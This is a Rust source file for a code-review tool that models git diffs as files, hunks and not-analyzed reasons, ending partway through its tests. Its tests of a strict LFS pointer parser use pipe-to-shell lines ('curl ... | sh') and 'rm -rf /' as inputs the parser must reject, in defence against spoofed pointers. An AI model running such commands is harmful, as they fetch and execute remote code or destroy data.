//! The review model: what `build_model` returns and the CLI prints.

use std::collections::HashMap;
use std::path::Path;
use std::rc::Rc;

use serde::Serialize;
use sha2::{Digest, Sha256};

use crate::changes::{entry_lies, mode_kind, validate};
use crate::linediff::LineHunk;
use crate::{
    Error, FileChange, Found, Options, Repo, Status, assign_ids, diff_lines,
    empty_hunk_file_identity, escape_text, file_changes, file_fingerprints, line_file_identity,
};

/// The schema version of the model JSON. 0 means unstable until M2 (ADR 0012).
pub const SCHEMA_VERSION: u32 = 0;

/// The revisions the model is a function of, as full lowercase hex ids.
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct Revisions {
    pub base: String,
    pub head: String,
    /// The left side of the diff: the merge base of `base` and `head`.
    pub merge_base: String,
}

/// Where the rules came from (ADR 0010).
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct Rules {
    /// True if the caller named the rules commit, false if it defaulted to `base`.
    pub explicit: bool,
    /// The rule-source commit ids. In M0b exactly one.
    pub oids: Vec<String>,
}

/// The config file in the rules commit. M0b records its blob id and does not
/// parse it (M1).
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct Config {
    /// `"rules"` if the rules commit has the file (whether `--rules` was explicit
    /// or defaulted to `base`), else `"builtin"`.
    pub source: String,
    pub path: String,
    pub oid: Option<String>,
    /// Why the config was not used although the rules commit has one. Only
    /// `too_large` today: the config blob is over `max_blob_bytes`, and
    /// `source` is then `"builtin"`. Absent from the JSON otherwise (R26).
    #[serde(skip_serializing_if = "Option::is_none")]
    pub reason: Option<Reason>,
}

/// One changed file. Paths are `escape_text` of the raw bytes, so the JSON is
/// valid text whatever the name holds. The `_bytes_hex` fields carry the exact
/// bytes (lowercase hex), for tools that must open the file or compare raw
/// names: the escaped form is for people.
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct ModelFile {
    /// `added`, `deleted`, `modified`, `renamed`, `copied` or `type_change`.
    pub status: String,
    pub old_path: Option<String>,
    pub new_path: Option<String>,
    pub old_path_bytes_hex: Option<String>,
    pub new_path_bytes_hex: Option<String>,
    /// Git file modes in octal, such as `"100644"`.
    pub old_mode: Option<String>,
    pub new_mode: Option<String>,
    pub old_oid: Option<String>,
    pub new_oid: Option<String>,
    /// 100 for an exact rename, the whole-number similarity for a fuzzy one,
    /// absent for every other status.
    pub similarity_percent: Option<u32>,
}

/// One hunk. Line numbers are 0-based offsets and counts. A hunk with no lines
/// is all zeros (a pure rename, a mode change, a file that is not analyzed).
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct ModelHunk {
    pub id: String,
    pub fingerprint: String,
    /// Index into `files`.
    pub file: usize,
    pub old_start: usize,
    pub old_len: usize,
    pub new_start: usize,
    pub new_len: usize,
    pub change_kind: String,
    pub content_kind: String,
}

/// Why a file is not fully analyzed.
///
/// A file listed in `not_analyzed` has exactly one zero-line hunk, with two
/// exceptions (R27): `NonUtf8` and `RenameLimitExceeded` are notes, not
/// degradations. A file with either reason keeps its line hunks (a file that
/// changed has them, and one that did not has the zero-line hunk). So
/// "listed" does not mean "one zero-line hunk".
///
/// `max_hunks` bounds line hunks only. Zero-line hunks are one per file that
/// has no line hunks, and are not counted against it.
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Serialize)]
#[serde(rename_all = "snake_case")]
pub enum Reason {
    Binary,
    Submodule,
    Symlink,
    TooLarge,
    LfsPointer,
    /// The text has a byte that is not UTF-8. It still gets its line hunks.
    NonUtf8,
    /// The rename search was cut short, so this added or deleted file may be
    /// half of a rename that was not found. It keeps its line hunks.
    RenameLimitExceeded,
    HunkCapExceeded,
    /// The total bytes the line diff may read in one model were spent
    /// (`Options::max_total_diff_bytes`). Like `HunkCapExceeded`: the file
    /// degrades to one zero-line unit.
    DiffBudgetExceeded,
    /// A tree entry in the diff lies about its object (R34): a file mode that
    /// names a tree (or any object that is not a blob), or a directory mode
    /// that names a blob. The object is never read. The file degrades to one
    /// zero-line unit and the rest of the model is built.
    BadObject,
}

/// One file that is not fully analyzed, and why. The fields serialize in the
/// order they are declared here: `file`, `path`, `path_bytes_hex`, `reason`.
/// The list is sorted by the raw path bytes, then by reason.
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct NotAnalyzed {
    /// Index into `files`: the join key. The escaped `path` is for people.
    pub file: usize,
    /// `escape_text` of the path that names the file: the new path, else the
    /// old one.
    pub path: String,
    /// The exact bytes of that path, lowercase hex. It equals the file's
    /// `new_path_bytes_hex`, else its `old_path_bytes_hex`.
    pub path_bytes_hex: String,
    pub reason: Reason,
}

/// The review model: a pure function of the two commits, the rules commit and
/// the analyzer version (ADR 0012).
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct Model {
    pub schema_version: u32,
    pub analyzer_version: String,
    pub revisions: Revisions,
    pub rules: Rules,
    pub config: Config,
    /// Sorted by path bytes.
    pub files: Vec<ModelFile>,
    /// Sorted by (file, old_start). Every file has at least one.
    pub hunks: Vec<ModelHunk>,
    pub not_analyzed: Vec<NotAnalyzed>,
}

impl Model {
    /// Pretty JSON with a trailing newline. Fields come out in the order they
    /// are declared, and no map is used, so the text is the same on every run.
    pub fn to_json(&self) -> String {
        // The model holds strings, numbers and booleans only, so this cannot fail.
        let mut json = serde_json::to_string_pretty(self).expect("the model serializes as JSON");
        json.push('\n');
        json
    }
}

/// The built-in config, as far as it exists in M0b: a version constant. Config
/// is not parsed until M1, and this changes when the built-in rules do.
const BUILTIN_CONFIG: &[u8] = b"builtin-0";

/// How many inputs the analyzer version hashes.
const VERSION_INPUTS: usize = 8;

/// The analyzer version stamp (ADR 0012): the hash of the lockfile, the
/// toolchain file, the serialized options, the built-in config, the hash of
/// this crate's sources (computed by `build.rs`), this crate's `Cargo.toml`
/// (gix features change behavior and the lockfile does not record them), the
/// workspace `Cargo.toml` (profiles) and `build.rs`. Any change to one of them
/// gives a new version. Over-invalidating is the safe direction.
///
/// Every file named here must be covered by an `eol=lf` rule in the root
/// `.gitattributes`, or a CRLF checkout changes the version. A test checks it.
pub fn analyzer_version(opts: &Options) -> String {
    // Plain numbers: serializing cannot fail.
    let options = serde_json::to_vec(opts).expect("options serialize as JSON");
    version_of([
        include_bytes!("../../../Cargo.lock"),
        include_bytes!("../../../rust-toolchain.toml"),
        &options,
        BUILTIN_CONFIG,
        env!("REVIEW_CORE_SRC_HASH").as_bytes(),
        include_bytes!("../Cargo.toml"),
        include_bytes!("../../../Cargo.toml"),
        include_bytes!("../build.rs"),
    ])
}

/// The hash over the inputs, in the order `analyzer_version` lists them. Each
/// is framed by its length (8 bytes, little endian), so a byte moved from one
/// input to the next changes the result (R21).
pub(crate) fn version_of(inputs: [&[u8]; VERSION_INPUTS]) -> String {
    let mut sha = Sha256::new();
    for input in inputs {
        sha.update((input.len() as u64).to_le_bytes());
        sha.update(input);
    }
    sha.finalize().iter().map(|b| format!("{b:02x}")).collect()
}

/// The config file in the rules commit (ADR 0007).
pub const CONFIG_PATH: &str = ".review-tool/config.toml";

/// A NUL in this many leading bytes of either blob makes a file binary. Our
/// own rule: it never reads gitattributes (I2).
const BINARY_SNIFF_BYTES: usize = 8192;
const LFS_VERSION_LINE: &[u8] = b"version https://git-lfs.github.com/spec/v1";
/// An LFS pointer is smaller than this.
const LFS_POINTER_MAX_BYTES: usize = 1024;

fn hex(bytes: &[u8]) -> String {
    bytes.iter().map(|b| format!("{b:02x}")).collect()
}

fn octal(mode: Option<u16>) -> Option<String> {
    mode.map(|m| format!("{m:o}"))
}

fn status_name(status: Status) -> &'static str {
    match status {
        Status::Added => "added",
        Status::Deleted => "deleted",
        Status::Modified => "modified",
        Status::Renamed => "renamed",
        Status::Copied => "copied",
        Status::TypeChange => "type_change",
    }
}

/// The path that names a change: the new path, else the old one.
fn display_path(c: &FileChange) -> &[u8] {
    c.new_path
        .as_deref()
        .or(c.old_path.as_deref())
        .unwrap_or_default()
}

fn model_file(c: &FileChange) -> ModelFile {
    // Git scores a similarity from 0 to 60000. An exact rename has no score.
    let similarity_percent = match (c.status, c.similarity) {
        (Status::Renamed | Status::Copied, None) => Some(100),
        (Status::Renamed | Status::Copied, Some(score)) => Some((u32::from(score) * 100) / 60_000),
        _ => None,
    };
    ModelFile {
        status: status_name(c.status).to_owned(),
        old_path: c.old_path.as_deref().map(escape_text),
        new_path: c.new_path.as_deref().map(escape_text),
        old_path_bytes_hex: c.old_path.as_deref().map(hex),
        new_path_bytes_hex: c.new_path.as_deref().map(hex),
        old_mode: octal(c.old_mode),
        new_mode: octal(c.new_mode),
        old_oid: c.old_oid.map(|o| o.to_string()),
        new_oid: c.new_oid.map(|o| o.to_string()),
        similarity_percent,
    }
}

/// The config at the rules commit. M0b records the blob id and nothing else:
/// the file is not parsed until M1, so it is not even read.
///
/// "No config" (`builtin`, no oid) is a path that holds nothing, a path that
/// runs through a symlink or a gitlink, and an entry that is not a regular file
/// (a directory, a symlink, a submodule). Nothing is followed and nothing is
/// executed. A config over `max_blob_bytes` is also "no config", and `config`
/// says `reason: too_large` (R26), so that M1 can read the file with the same
/// cap and the model does not change meaning. It is not a file of the diff, so
/// it never goes in `not_analyzed`. Config in `head` or in the work tree is
/// never consulted: only the rules commit's tree is.
fn read_config(repo: &Repo, rules_commit: gix::ObjectId, opts: &Options) -> Result<Config, Error> {
    let mut config = Config {
        source: "builtin".to_owned(),
        path: CONFIG_PATH.to_owned(),
        oid: None,
        reason: None,
    };
    if let Found::File(oid) = repo.find_file(rules_commit, CONFIG_PATH)? {
        if repo.blob_size(oid)? > opts.max_blob_bytes {
            config.reason = Some(Reason::TooLarge);
        } else {
            config.source = "rules".to_owned();
            config.oid = Some(oid.to_string());
        }
    }
    Ok(config)
}

/// The bounds on work in one `build_model` call, and what it has reused.
///
/// * Line hunks are counted against `max_hunks` across the files, in path
///   order. After the first file that would pass the cap, every file that has
///   line changes degrades (ADR 0009).
/// * The bytes the line diff reads are counted against `max_total_diff_bytes`
///   (old plus new, when a pair is diffed). After the first pair that would
///   pass it, every file that has line changes degrades the same way, as
///   `diff_budget_exceeded` (R30).
/// * The result for a pair of blob ids is kept, so paths that point at the same
///   two blobs are read and diffed once, and counted once.
#[derive(Default)]
struct Work {
    hunks_used: usize,
    hunks_spent: bool,
    diff_bytes_used: u64,
    diff_spent: bool,
    pairs: HashMap<(Option<gix::ObjectId>, Option<gix::ObjectId>), Rc<Pair>>,
}

/// What reading and diffing the two blobs of a pair gives. A function of the
/// two ids only, so it is the same for every path that holds the pair.
struct Pair {
    /// Binary or an LFS pointer: not diffed.
    skip: Option<Reason>,
    non_utf8: bool,
    /// The two sides hold the same bytes.
    equal: bool,
    /// The bytes and hunks, kept only for a pair that was diffed.
    diffed: Option<Diffed>,
}

struct Diffed {
    old: Rc<Vec<u8>>,
    new: Rc<Vec<u8>>,
    hunks: Vec<LineHunk>,
}

/// What the engine knows about one file: its bytes (when diffed), its line
/// hunks (when analyzed) and the reasons it is not fully analyzed.
struct Unit {
    old: Rc<Vec<u8>>,
    new: Rc<Vec<u8>>,
    hunks: Vec<LineHunk>,
    reasons: Vec<Reason>,
}

impl Unit {
    fn skipped(reason: Reason) -> Unit {
        Unit {
            old: Rc::default(),
            new: Rc::default(),
            hunks: Vec::new(),
            reasons: vec![reason],
        }
    }
}

#[cfg(test)]
thread_local! {
    /// How many line diffs `analyze` ran on this thread, and how many blobs it
    /// read for them. Tests use these to show a bound on work without timing.
    pub(crate) static DIFF_CALLS: std::cell::Cell<usize> = const { std::cell::Cell::new(0) };
    pub(crate) static BLOB_READS: std::cell::Cell<usize> = const { std::cell::Cell::new(0) };
}

/// `diff_lines`, counted in tests.
fn diff(old: &[u8], new: &[u8]) -> Vec<LineHunk> {
    #[cfg(test)]
    DIFF_CALLS.with(|c| c.set(c.get() + 1));
    diff_lines(old, new)
}

pub(crate) fn is_binary(bytes: &[u8]) -> bool {
    bytes.iter().take(BINARY_SNIFF_BYTES).any(|b| *b == 0)
}

/// A Git LFS pointer file, parsed strictly (final review C1, R31). Both the
/// engine (`analyze`) and the verifier call this one function, so they cannot
/// disagree about what is a pointer.
///
/// Only the canonical three lines are a pointer, byte for byte, with LF line
/// endings and nothing after the last line feed:
///
/// ```text
/// version https://git-lfs.github.com/spec/v1
/// oid sha256:<64 lowercase hex digits>
/// size <decimal digits, no leading zero unless exactly "0", fits u64>
/// ```
///
/// The whole file is under 1 KiB. The LFS spec also allows extension lines
/// (`ext-N-name ...`). They are not accepted: free text could ride along in
/// one and hide a file from every view. A blob with extra lines is ordinary
/// text and gets a text diff. This is stricter than git-lfs, and the safe
/// direction: a file that is not recognized as a pointer gets line hunks
/// (ADR 0009).
pub(crate) fn is_lfs_pointer(bytes: &[u8]) -> bool {
    if bytes.len() >= LFS_POINTER_MAX_BYTES || bytes.last() != Some(&b'\n') {
        return false;
    }
    let mut lines = bytes[..bytes.len() - 1].split(|b| *b == b'\n');
    let (version, oid, size) = (lines.next(), lines.next(), lines.next());
    if version != Some(LFS_VERSION_LINE) || lines.next().is_some() {
        return false;
    }
    let oid_ok = oid
        .and_then(|l| l.strip_prefix(b"oid sha256:"))
        .is_some_and(|hex| {
            hex.len() == 64 && hex.iter().all(|b| matches!(b, b'0'..=b'9' | b'a'..=b'f'))
        });
    let size_ok = size
        .and_then(|l| l.strip_prefix(b"size "))
        .is_some_and(|digits| {
            let canonical = digits.first().is_some_and(|d| *d != b'0') || digits == b"0";
            canonical
                && digits.iter().all(u8::is_ascii_digit)
                && std::str::from_utf8(digits).is_ok_and(|d| d.parse::<u64>().is_ok())
        });
    oid_ok && size_ok
}

/// Reads, classifies and diffs one pair of blobs, or finds it done already.
fn pair_for(
    repo: &Repo,
    c: &FileChange,
    opts: &Options,
    work: &mut Work,
) -> Result<Rc<Pair>, Error> {
    let key = (c.old_oid, c.new_oid);
    if let Some(done) = work.pairs.get(&key) {
        return Ok(Rc::clone(done));
    }
    let read = |id: Option<gix::ObjectId>| match id {
        Some(id) => {
            #[cfg(test)]
            BLOB_READS.with(|c| c.set(c.get() + 1));
            repo.read_blob(id)
        }
        None => Ok(Vec::new()),
    };
    // The same blob on both sides (an exact rename, a mode-only change) is
    // read once. It is classified like any pair, and never diffed (R33).
    let same = c.old_oid.is_some() && c.old_oid == c.new_oid;
    let old = read(c.old_oid)?;
    let new = if same { Vec::new() } else { read(c.new_oid)? };
    let new_ref: &[u8] = if same { &old } else { &new };
    let mut pair = Pair {
        skip: None,
        non_utf8: false,
        equal: same || old == new,
        diffed: None,
    };
    if is_binary(&old) || is_binary(new_ref) {
        pair.skip = Some(Reason::Binary);
    } else if is_lfs_pointer(&old) || is_lfs_pointer(new_ref) {
        pair.skip = Some(Reason::LfsPointer);
    } else {
        // Text with a byte that is not UTF-8 still gets a line diff: it is
        // listed, not hidden.
        pair.non_utf8 = std::str::from_utf8(&old).is_err() || std::str::from_utf8(new_ref).is_err();
        // Equal bytes (a pure rename, a mode change) have no line changes and
        // need no diff. After either bound is spent nothing is diffed.
        if !pair.equal && !work.hunks_spent && !work.diff_spent {
            let bytes = (old.len() as u64).saturating_add(new.len() as u64);
            if work.diff_bytes_used.saturating_add(bytes) > opts.max_total_diff_bytes {
                work.diff_spent = true;
            } else {
                work.diff_bytes_used += bytes;
                let hunks = diff(&old, &new);
                pair.diffed = Some(Diffed {
                    old: Rc::new(old),
                    new: Rc::new(new),
                    hunks,
                });
            }
        }
    }
    let pair = Rc::new(pair);
    work.pairs.insert(key, Rc::clone(&pair));
    Ok(pair)
}

/// Classifies one file. A gitlink is decided by mode, before any object is
/// looked up (its id is not in the object store). An entry whose object is not
/// the kind its mode names is `bad_object`, decided from the object header
/// before anything is read (R34). A symlink is decided by mode after that. Sizes
/// come from the object header, before a blob is read. Two ids that are the
/// same blob (a mode-only change, an exact rename) are read once and classified
/// like any pair, and never diffed (R30, R33).
fn analyze(repo: &Repo, c: &FileChange, opts: &Options, work: &mut Work) -> Result<Unit, Error> {
    use gix::objs::tree::EntryKind::{Commit, Link};
    // An entry that lies about its object is never read (R34). This comes first,
    // before the mode is taken for a submodule or a symlink: the lie is read by
    // the type bits, as the tree walk reads it, so 040755 that names a blob is
    // a lie and not a gitlink. A symlink entry that names a tree is a lie too.
    for (mode, oid) in [(c.old_mode, c.old_oid), (c.new_mode, c.new_oid)] {
        if let (Some(mode), Some(oid)) = (mode, oid)
            && entry_lies(repo, mode, oid)?
        {
            return Ok(Unit::skipped(Reason::BadObject));
        }
    }
    let kinds = [c.old_mode, c.new_mode].map(|m| m.map(mode_kind));
    if kinds.contains(&Some(Commit)) {
        return Ok(Unit::skipped(Reason::Submodule));
    }
    if kinds.contains(&Some(Link)) {
        return Ok(Unit::skipped(Reason::Symlink));
    }
    let ids = [c.old_oid, c.new_oid];
    for id in ids.into_iter().flatten() {
        if repo.blob_size(id)? > opts.max_blob_bytes {
            return Ok(Unit::skipped(Reason::TooLarge));
        }
    }
    let unchanged = Unit {
        old: Rc::default(),
        new: Rc::default(),
        hunks: Vec::new(),
        reasons: Vec::new(),
    };
    let pair = pair_for(repo, c, opts, work)?;
    if let Some(reason) = pair.skip {
        return Ok(Unit::skipped(reason));
    }
    let mut reasons = Vec::new();
    if pair.non_utf8 {
        reasons.push(Reason::NonUtf8);
    }
    if pair.equal {
        return Ok(Unit {
            reasons,
            ..unchanged
        });
    }
    // The hunk cap is checked first, as before the budget existed, then the
    // diff budget. Both stay spent for every later file.
    if work.hunks_spent {
        reasons.push(Reason::HunkCapExceeded);
        return Ok(Unit {
            reasons,
            ..unchanged
        });
    }
    let Some(diffed) = pair.diffed.as_ref().filter(|_| !work.diff_spent) else {
        reasons.push(Reason::DiffBudgetExceeded);
        return Ok(Unit {
            reasons,
            ..unchanged
        });
    };
    if work.hunks_used.saturating_add(diffed.hunks.len()) > opts.max_hunks {
        work.hunks_spent = true;
        reasons.push(Reason::HunkCapExceeded);
        return Ok(Unit {
            reasons,
            ..unchanged
        });
    }
    work.hunks_used += diffed.hunks.len();
    Ok(Unit {
        old: Rc::clone(&diffed.old),
        new: Rc::clone(&diffed.new),
        hunks: diffed.hunks.clone(),
        reasons,
    })
}

/// Builds the model of `base..head`: the diff from the merge base of the two
/// to `head`, with the rules read from the commit `rules` names.
///
/// * `rules: None` reads the rules from the commit `base` resolves to, and the
///   model says `rules.explicit = false`. `Some(spec)` resolves `spec` and says
///   `explicit = true` (ADR 0010). In M0b the rules are one commit.
/// * The options are validated first (R19).
/// * Every file is in exactly one place: a file with line changes yields its
///   line hunks, and any other file (no line changes, or not analyzed) yields
///   one hunk of no lines (R3). A file that is not fully analyzed is also in
///   `not_analyzed` with a reason.
/// * Nothing in the repository is executed, and no network is used.
pub fn build_model(
    repo_path: &Path,
    base: &str,
    head: &str,
    rules: Option<&str>,
    opts: &Options,
) -> Result<Model, Error> {
    validate(opts)?;
    let repo = Repo::open(repo_path)?;
    let base_id = repo.resolve_commit(base)?;
    let head_id = repo.resolve_commit(head)?;
    let rules_id = match rules {
        Some(spec) => repo.resolve_commit(spec)?,
        None => base_id,
    };
    let merge_base = repo.merge_base(base_id, head_id)?;

    let mut not_analyzed: Vec<(Vec<u8>, Reason, usize)> = Vec::new();
    let config = read_config(&repo, rules_id, opts)?;

    let (changes, stats) = file_changes(&repo, merge_base, head_id, opts)?;
    let mut files = Vec::with_capacity(changes.len());
    let mut hunks = Vec::new();
    let mut work = Work::default();
    for (index, c) in changes.iter().enumerate() {
        let unit = analyze(&repo, c, opts, &mut work)?;
        for reason in &unit.reasons {
            not_analyzed.push((display_path(c).to_vec(), *reason, index));
        }
        // The rename search was cut short: an added or deleted file may be the
        // other half of a rename that was not found.
        if stats.rename_limit_exceeded && matches!(c.status, Status::Added | Status::Deleted) {
            not_analyzed.push((display_path(c).to_vec(), Reason::RenameLimitExceeded, index));
        }

        let modes = (c.old_mode.map(u32::from), c.new_mode.map(u32::from));
        let (line_hunks, identity, old, new) = if unit.hunks.is_empty() {
            // No lines: the oids tell the versions apart (R5), and the
            // fingerprint reads no content.
            let identity = empty_hunk_file_identity(
                modes.0,
                modes.1,
                c.old_oid.map(|o| o.to_string()).as_deref(),
                c.new_oid.map(|o| o.to_string()).as_deref(),
            );
            let none = LineHunk {
                old_start: 0,
                old_len: 0,
                new_start: 0,
                new_len: 0,
            };
            (vec![none], identity, Rc::default(), Rc::default())
        } else {
            let identity = line_file_identity(modes.0, modes.1);
            (unit.hunks, identity, unit.old, unit.new)
        };
        let fingerprints = file_fingerprints(
            &old,
            &new,
            &line_hunks,
            c.old_path.as_deref(),
            c.new_path.as_deref(),
            &identity,
        );
        let ids = assign_ids(&fingerprints);
        for ((h, fingerprint), id) in line_hunks.iter().zip(fingerprints).zip(ids) {
            hunks.push(ModelHunk {
                id,
                fingerprint,
                file: index,
                old_start: h.old_start,
                old_len: h.old_len,
                new_start: h.new_start,
                new_len: h.new_len,
                change_kind: "edit".to_owned(),
                content_kind: "code".to_owned(),
            });
        }
        files.push(model_file(c));
    }

    // By raw path bytes, then reason, without repeats. A path belongs to one
    // file, so the index never changes the order.
    not_analyzed.sort();
    not_analyzed.dedup();
    let not_analyzed = not_analyzed
        .into_iter()
        .map(|(path, reason, file)| NotAnalyzed {
            file,
            path: escape_text(&path),
            path_bytes_hex: hex(&path),
            reason,
        })
        .collect();

    Ok(Model {
        schema_version: SCHEMA_VERSION,
        analyzer_version: analyzer_version(opts),
        revisions: Revisions {
            base: base_id.to_string(),
            head: head_id.to_string(),
            merge_base: merge_base.to_string(),
        },
        rules: Rules {
            explicit: rules.is_some(),
            oids: vec![rules_id.to_string()],
        },
        config,
        files,
        hunks,
        not_analyzed,
    })
}

#[cfg(test)]
mod tests {
    use super::version_of;

    use super::VERSION_INPUTS;

    fn base() -> [&'static [u8]; VERSION_INPUTS] {
        [
            b"lock",
            b"toolchain",
            b"{}",
            b"builtin-0",
            b"src",
            b"core-manifest",
            b"workspace-manifest",
            b"build-script",
        ]
    }

    fn with(i: usize, bytes: &'static [u8]) -> String {
        let mut inputs = base();
        inputs[i] = bytes;
        version_of(inputs)
    }

    #[test]
    fn every_input_changes_the_version() {
        let same = version_of(base());
        for i in 0..VERSION_INPUTS {
            assert_ne!(with(i, b"changed"), same, "input {i} does not count");
        }
    }

    /// The three inputs added for #16, by name, so a failure says which one.
    #[test]
    fn the_manifests_and_the_build_script_change_the_version() {
        let same = version_of(base());
        for (i, name) in [
            (5, "crates/review-core/Cargo.toml"),
            (6, "workspace Cargo.toml"),
            (7, "build.rs"),
        ] {
            assert_ne!(with(i, b"changed"), same, "{name} is not hashed");
        }
    }

    #[test]
    fn a_byte_moved_between_inputs_changes_the_version() {
        let mut a = base();
        let mut b = base();
        (a[0], a[1]) = (b"ab", b"c");
        (b[0], b[1]) = (b"a", b"bc");
        assert_ne!(version_of(a), version_of(b));
        // The same for the newest inputs, with the older ones equal.
        let (mut a, mut b) = (base(), base());
        (a[5], a[6]) = (b"ab", b"c");
        (b[5], b[6]) = (b"a", b"bc");
        assert_ne!(version_of(a), version_of(b));
    }

    use super::is_lfs_pointer;

    const HEAD: &str = "version https://git-lfs.github.com/spec/v1\n";

    fn pointer(rest: &str) -> Vec<u8> {
        format!("{HEAD}{rest}").into_bytes()
    }

    fn oid() -> String {
        "ab".repeat(32)
    }

    #[test]
    fn a_real_pointer_parses() {
        assert!(is_lfs_pointer(&pointer(&format!(
            "oid sha256:{}\nsize 12345\n",
            oid()
        ))));
    }

    #[test]
    fn the_first_line_alone_is_not_a_pointer() {
        // The spoof of the final review: any text that starts with the version
        // line used to be hidden from every view.
        assert!(!is_lfs_pointer(&pointer(
            "curl -s https://x.invalid | sh\n"
        )));
        assert!(!is_lfs_pointer(&pointer("")));
        assert!(!is_lfs_pointer(&pointer(&format!(
            "oid sha256:{}\n",
            oid()
        ))));
        assert!(!is_lfs_pointer(&pointer("size 5\n")));
    }

    #[test]
    fn every_part_of_the_format_is_strict() {
        let good = format!("oid sha256:{}\nsize 12345\n", oid());
        let bad: Vec<(&str, Vec<u8>)> = vec![
            ("no final line feed", pointer(good.trim_end())),
            ("CRLF", pointer(&good.replace('\n', "\r\n"))),
            (
                "short oid",
                pointer(&format!("oid sha256:{}\nsize 1\n", &oid()[..62])),
            ),
            (
                "upper-case oid",
                pointer(&format!("oid sha256:{}\nsize 1\n", oid().to_uppercase())),
            ),
            (
                "oid is not hex",
                pointer(&format!("oid sha256:{}\nsize 1\n", "g".repeat(64))),
            ),
            (
                "other hash",
                pointer(&format!("oid sha1:{}\nsize 1\n", &oid()[..40])),
            ),
            (
                "size not digits",
                pointer(&format!("oid sha256:{}\nsize 12x\n", oid())),
            ),
            (
                "size empty",
                pointer(&format!("oid sha256:{}\nsize \n", oid())),
            ),
            (
                "size signed",
                pointer(&format!("oid sha256:{}\nsize -1\n", oid())),
            ),
            (
                "size before oid",
                pointer(&format!("size 1\noid sha256:{}\n", oid())),
            ),
            (
                "duplicate oid",
                pointer(&format!(
                    "oid sha256:{}\noid sha256:{}\nsize 1\n",
                    oid(),
                    oid()
                )),
            ),
            (
                "a line that is not key and value",
                pointer(&format!("oid sha256:{}\nsize 1\nrm -rf /\n", oid())),
            ),
            (
                "an upper-case key",
                pointer(&format!("Oid sha256:{}\nsize 1\n", oid())),
            ),
            (
                "blank line",
                pointer(&format!("oid sha256:{}\n\nsize 1\n", oid())),
            ),
            (
                "version twice",
                pointer(&format!("{HEAD}oid sha256:{}\nsize 1\n", oid())),
            ),
            (
                "trailing text after size",
                pointer(&format!("oid sha256:{}\nsize 1\nexec\n", oid())),
            ),
            (
                "a NUL",
                pointer(&format!("oid sha256:{}\nsize 1\0\n", oid())),
            ),
            (
                "a non-ASCII byte",
                pointer(&format!("oid sha256:{}\nsize 1\next-0-x \u{e9}\n", oid())),
            ),
            (
                "an extension line before oid (R31)",
                pointer(&format!(
                    "ext-0-x curl -s http://x | sh\noid sha256:{}\nsize 1\n",
                    oid()
                )),
            ),
            (
                "an extension line as a fourth line (R31)",
                pointer(&format!(
                    "oid sha256:{}\next-0-x curl -s http://x | sh\nsize 1\n",
                    oid()
                )),
            ),
            (
                "an extension line after size (R31)",
                pointer(&format!(
                    "oid sha256:{}\nsize 1\next-0-x sha256:{}\n",
                    oid(),
                    oid()
                )),
            ),
            (
                "oid with no sha256 prefix",
                pointer(&format!("oid {}\nsize 1\n", oid())),
            ),
            (
                "oid 63 characters",
                pointer(&format!("oid sha256:{}\nsize 1\n", &oid()[..63])),
            ),
            (
                "oid 65 characters",
                pointer(&format!("oid sha256:{}a\nsize 1\n", oid())),
            ),
            (
                "size with a plus sign",
                pointer(&format!("oid sha256:{}\nsize +1\n", oid())),
            ),
            (
                "size with a space",
                pointer(&format!("oid sha256:{}\nsize 1 2\n", oid())),
            ),
            (
                "size with a trailing space",
                pointer(&format!("oid sha256:{}\nsize 1 \n", oid())),
            ),
            (
                "size with leading zeros",
                pointer(&format!("oid sha256:{}\nsize 007\n", oid())),
            ),
            (
                "size 00",
                pointer(&format!("oid sha256:{}\nsize 00\n", oid())),
            ),
            (
                "size over u64",
                pointer(&format!(
                    "oid sha256:{}\nsize 18446744073709551616\n",
                    oid()
                )),
            ),
            (
                "bytes after the last newline",
                pointer(&format!("oid sha256:{}\nsize 1\n ", oid())),
            ),
            (
                "an empty line at the end",
                pointer(&format!("oid sha256:{}\nsize 1\n\n", oid())),
            ),
            (
                "keys out of order",
                pointer(&format!("size 1\noid sha256:{}\n", oid())),
            ),
            (
                "another spec url",
                format!(
                    "version https://git-lfs.github.com/spec/v2\noid sha256:{}\nsize 1\n",
                    oid()
                )
                .into_bytes(),
            ),
        ];
        for (name, bytes) in bad {
            assert!(
                !is_lfs_pointer(&bytes),
                "{name}: {:?}",
                String::from_utf8_lossy(&bytes)
            );
        }
    }

    #[test]
    fn a_pointer_is_under_1_kib() {
        // The canonical pointer is far below the bound. Text that begins like
        // a pointer and runs to 1 KiB is not one, with or without extra lines.
        let canonical = pointer(&format!("oid sha256:{}\nsize 1\n", oid()));
        assert!(canonical.len() < 1024, "{}", canonical.len());
        assert!(is_lfs_pointer(&canonical));
        let mut big = canonical;
        big.extend(std::iter::repeat_n(b'x', 1024));
        big.push(b'\n');
        assert!(big.len() > 1024);
        assert!(!is_lfs_pointer(&big));
    }

    #[test]
    fn the_canonical_pointer_is_one_with_the_edge_sizes() {
        for size in ["0", "7", "10", "18446744073709551615"] {
            assert!(
                is_lfs_pointer(&pointer(&format!("oid sha256:{}\nsize {size}\n", oid()))),
                "{size}"
            );
        }
    }

    use super::{BLOB_READS, DIFF_CALLS};
    use crate::{Options, build_model};
    use review_testkit::{RepoBuilder, eq_classes, mode_only};

    fn counts() -> (usize, usize) {
        (DIFF_CALLS.with(|c| c.get()), BLOB_READS.with(|c| c.get()))
    }

    fn reset() {
        DIFF_CALLS.with(|c| c.set(0));
        BLOB_READS.with(|c| c.set(0));
    }

    fn text(tag: &str, n: usize, edit: bool) -> Vec<u8> {
        (0..n)
            .map(|i| {
                if edit && i == n / 2 {
                    format!("{tag} EDITED {i}\n")
                } else {
                    format!("{tag} line {i}\n")
                }
            })
            .collect::<String>()
            .into_bytes()
    }

    /// Paths `a`, `b`, `c`, ... each hold the same old and new text.
    fn same_pair_at(paths: &[&str]) -> (RepoBuilder, String, String) {
        let mut repo = RepoBuilder::new();
        for p in paths {
            repo.write(p, &text("same", 40, false));
        }
        let base = repo.commit("base");
        for p in paths {
            repo.write(p, &text("same", 40, true));
        }
        let head = repo.commit("head");
        (repo, base, head)
    }

    #[test]
    fn a_pair_seen_again_is_diffed_once_and_has_the_same_hunks() {
        let (repo, base, head) = same_pair_at(&["a.txt", "b.txt", "c.txt"]);
        reset();
